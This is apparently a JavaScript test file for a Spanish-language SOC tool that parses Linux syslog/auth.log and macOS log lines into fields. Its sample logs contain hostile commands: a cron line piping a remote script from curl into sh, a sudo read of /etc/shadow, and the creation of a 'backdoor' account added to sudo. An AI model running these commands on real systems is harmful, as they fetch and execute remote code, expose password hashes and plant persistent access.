// Entrada de logs de texto de Linux y macOS (js/fuentes.js): syslog / auth.log y líneas con marca ISO.
const fs = require('fs');
const path = require('path');
const vm = require('vm');
const results = [];
const check = (n, ok, x = '') => results.push((ok ? 'PASS ' : 'FAIL ') + n + (x ? ' — ' + x : ''));
const root = path.join(__dirname, '..');
vm.runInThisContext(fs.readFileSync(path.join(root, 'js/fuentes.js'), 'utf8'));
const F = globalThis.SOCFUENTES;

const auth = [
  'Dec  7 10:00:01 web01 sshd[1234]: Failed password for invalid user admin from 203.0.113.9 port 51234 ssh2',
  'Dec  7 10:00:05 web01 sshd[1235]: Failed password for jperez from 10.1.1.9 port 50022 ssh2',
  'Dec  7 10:00:09 web01 sshd[1236]: Accepted publickey for jperez from 198.51.100.7 port 40000 ssh2: RSA SHA256:abc',
  'Dec  7 10:00:12 web01 sshd[1237]: Invalid user oracle from 192.0.2.44 port 4455',
  'Dec  7 10:01:00 web01 sudo:    jperez : TTY=pts/0 ; PWD=/home/jperez ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow',
  'Dec  7 10:01:30 web01 su[2000]: pam_unix(su:session): session opened for user root by jperez(uid=1000)',
  'Dec  7 10:02:00 web01 useradd[3000]: new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash',
  'Dec  7 10:02:10 web01 usermod[3001]: add \'backdoor\' to group \'sudo\'',
  'Dec  7 10:03:00 web01 CRON[4000]: (root) CMD (curl -s http://203.0.113.5/x.sh | sh)',
  'Dec  7 10:04:00 web01 systemd[1]: Started Session 12 of user jperez.',
];
const r = F.parsear(auth.join('\n'), { anio: 2026 });

check('syslog: cada línea válida produce una fila', r.filas.length === auth.length && r.omitidas === 0, `filas ${r.filas.length}, omitidas ${r.omitidas}`);
check('syslog: la marca de tiempo usa el año indicado', r.filas[0].Timestamp === '2026-12-07 10:00:01');
check('syslog: fallo de SSH con usuario inválido y origen', r.filas[0].Status === 'Failure' && r.filas[0].User === 'admin' && r.filas[0].SourceIP === '203.0.113.9' && /Inicio de sesión fallido/.test(r.filas[0].Action));
check('syslog: inicio de SSH exitoso (publickey) con origen', r.filas[2].Status === 'Success' && r.filas[2].User === 'jperez' && r.filas[2].SourceIP === '198.51.100.7' && /publickey/.test(r.filas[2].Action));
check('syslog: "Invalid user" es un fallo con usuario y origen', r.filas[3].Status === 'Failure' && r.filas[3].User === 'oracle' && r.filas[3].SourceIP === '192.0.2.44');
check('syslog: sudo deja el comando en Process y el usuario que lo ejecutó', r.filas[4].Process === '/usr/bin/cat /etc/shadow' && r.filas[4].User === 'jperez' && /como root/.test(r.filas[4].Action));
check('syslog: su registra el cambio a root por jperez', r.filas[5].User === 'jperez' && /root/.test(r.filas[5].Action) && r.filas[5].Status === 'Success');
check('syslog: useradd registra la cuenta nueva', r.filas[6].User === 'backdoor' && /Cuenta local creada/.test(r.filas[6].Action));
check('syslog: usermod registra la pertenencia al grupo', r.filas[7].User === 'backdoor' && /grupo sudo/.test(r.filas[7].Action));
check('syslog: cron conserva el comando completo', r.filas[8].Process === 'curl -s http://203.0.113.5/x.sh | sh' && r.filas[8].User === 'root');
check('syslog: las líneas sin formato de interés se conservan como evento genérico', r.filas[9].Process === 'systemd' && r.filas[9].Status === '' && r.filas[9].Host === 'web01');

const mac = [
  '2026-12-07 10:00:01.123456-0400 mac-01 sudo[88]: jperez : TTY=ttys000 ; PWD=/Users/jperez ; USER=root ; COMMAND=/usr/bin/dscl . -create /Users/evil',
  '2026-12-07T10:05:00.000Z mac-01 sshd[99]: Failed password for jperez from 203.0.113.20 port 22 ssh2',
];
const m = F.parsear(mac.join('\n'));
check('macOS: marca ISO con zona horaria se reconoce', m.formato === 'iso' && m.filas.length === 2 && m.filas[0].Timestamp === '2026-12-07 10:00:01');
check('macOS: el host va en Host y el comando de sudo en Process', m.filas[0].Host === 'mac-01' && /dscl \. -create/.test(m.filas[0].Process));
check('macOS: SSH con marca ISO conserva usuario y origen', m.filas[1].User === 'jperez' && m.filas[1].SourceIP === '203.0.113.20' && m.filas[1].Status === 'Failure');

const mezcla = F.parsear('esto no es un log\n\nDec  7 10:00:00 h1 x: ok\nDec 99 10:00:00 h1 x: mes raro', { anio: 2026 });
check('líneas sin formato se cuentan como omitidas, no se pierden en silencio', mezcla.filas.length === 1 && mezcla.omitidas === 2, `filas ${mezcla.filas.length}, omitidas ${mezcla.omitidas}`);
check('texto vacío no produce filas', F.parsear('').filas.length === 0 && F.parsear(null).filas.length === 0);
check('CRLF se trata igual que LF', F.parsear(auth.join('\r\n'), { anio: 2026 }).filas.length === auth.length);

const bad = results.filter((x) => x.startsWith('FAIL')).length;
results.forEach((x) => console.log(x));
console.log(bad ? `FALLOS: ${bad}` : 'Todas las comprobaciones pasaron.');
process.exit(bad ? 1 : 0);
